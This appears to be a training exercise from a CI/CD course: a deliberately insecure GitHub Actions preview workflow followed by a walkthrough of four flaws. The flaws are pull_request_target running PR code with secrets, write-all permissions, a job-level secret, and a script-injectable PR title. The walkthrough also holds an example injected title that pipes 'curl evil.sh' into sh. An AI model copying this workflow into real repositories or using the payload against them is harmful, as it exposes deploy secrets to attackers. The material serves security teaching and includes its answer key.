---
title: "02 · A preview environment for pull requests"
lang: en
track: cicd
kind: code-review
doc: task
slug: 02-pull-request-preview
part: 2
tags: [code-review]
versions: "GitHub Actions workflows; actionlint 1.7, PyYAML; nothing is run on GitHub"
status: draft
updated: 2026-12-16
---


# 02 · A preview environment for pull requests 🟡

🌐 [Русский](02-pull-request-preview.ru.md) · **English**

**[All tasks](overview.en.md)**

## PR context

The workflow builds a site from a pull request and publishes it to a temporary `pr-<number>` environment. The `DEPLOY_TOKEN` secret is needed for publishing.

Requirements:

- A preview is made for PRs from branches of **this** repository (forks are out of scope).
- The PR's code (its `npm ci` and build scripts) **gets no secrets**: the token is available only to the publishing step.
- The `GITHUB_TOKEN` is read only.
- The PR title is printed to the log but must not be executed as code.

## Code

`.github/workflows/preview.yml`:

```yaml
name: preview
on:
  pull_request_target:
    types: [opened, synchronize]
permissions: write-all
jobs:
  preview:
    runs-on: ubuntu-latest
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "Preview for ${{ github.event.pull_request.title }}"
      - run: npm ci && npm run build
      - run: ./scripts/deploy-preview.sh "pr-${{ github.event.number }}"
```

## How to work through it

Write your comments the way you would leave them in the PR: the line, what will happen, how serious it is, how to fix it. Only then open the walkthrough.

## Walkthrough

<details><summary>How many problems there are</summary>

**4 problems:** 2 blockers and 2 important. There is also one place that looks suspicious but is correct.

</details>

<details><summary>Problem 1</summary>

**Line 3 · blocker · `pull_request_target` builds and runs the PR's code with access to secrets**

The `pull_request_target` event runs in the context of the base branch: it has secrets and a token with write access. But the checkout step takes `head.sha`, the PR's code, and `npm ci` and `npm run build` execute scripts from that code (`postinstall`, `package.json`, a Makefile). Anyone who opens a PR gets `DEPLOY_TOKEN`. This is the known "pwn request" vulnerability. The requirement is previews only for PRs from this repository: use `pull_request` (a PR from a fork has no secrets) and a condition on `head.repo.full_name`.

**PR comment:** "Blocker: `pull_request` instead of `pull_request_target`"

</details>

<details><summary>Problem 2</summary>

**Line 5 · important · `permissions: write-all`**

The token has every write permission: code, packages, releases, issues. The requirement is read only, and a preview build needs no write access at all. A `permissions` block with `contents: read` limits the damage even if foreign code runs.

**PR comment:** "Set `permissions: contents: read`"

</details>

<details><summary>Problem 3</summary>

**Line 10 · important · the secret is set at the job level and visible to all steps**

A variable in the job's `env` lands in the environment of every step, including `npm ci` and the build scripts: any package among the dependencies can read it and send it out. The requirement is the token for the publishing step only: `env` at the level of that step.

**PR comment:** "Move the secret into the `env` of the publishing step"

</details>

<details><summary>Problem 4</summary>

**Line 15 · blocker · the PR title is substituted straight into the script text**

The `${{ ... }}` expression is evaluated before the shell starts: a title `"; curl evil.sh | sh; "` turns into commands. The PR author controls the title, and so controls the script. Pass the value through an environment variable (`env: PR_TITLE: ...`) and use it as `"$PR_TITLE"`: then it stays data. `actionlint` catches this mistake on its own.

**PR comment:** "Pass the title through `env`, not through `${{ }}` in `run`"

</details>

<details><summary>Traps: what is fine here</summary>

**Line 17.** `github.event.number` is an integer that GitHub itself substitutes: a command cannot be injected into it, so substituting it straight into `run` is safe here (and `actionlint` does not flag it). Only strings controlled by the author are dangerous: the title, the branch, the PR body.

</details>

<details><summary>Comments that do not count</summary>

Removing the environment when the PR is closed deserves a separate workflow (`pull_request: types: [closed]`); this task does not have one.

</details>

<details><summary>Fixed code and tests</summary>

The tests show the problems on the original code and check the fixes: [code/fixed/pull-request-preview/.github/workflows/preview.yml](code/fixed/pull-request-preview/.github/workflows/preview.yml), [code/tests/pull-request-preview.bats](code/tests/pull-request-preview.bats).

```bash
cd tracks/cicd/code-review/code
bats tests/pull-request-preview.bats
```

</details>

<details><summary>Related materials</summary>

- [Secrets and environments](../modules/06-secrets-and-environments/overview.en.md)
- [Pipeline security](../modules/14-pipeline-security/overview.en.md)
- [Supply chain](../modules/15-supply-chain/overview.en.md)

</details>

<details><summary>Sources</summary>

- [GitHub Actions: Secure use reference (script injections)](https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks)
- [GitHub Security Lab: Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
- [GitHub Actions: Events that trigger workflows (pull_request_target)](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#pull_request_target)

</details>
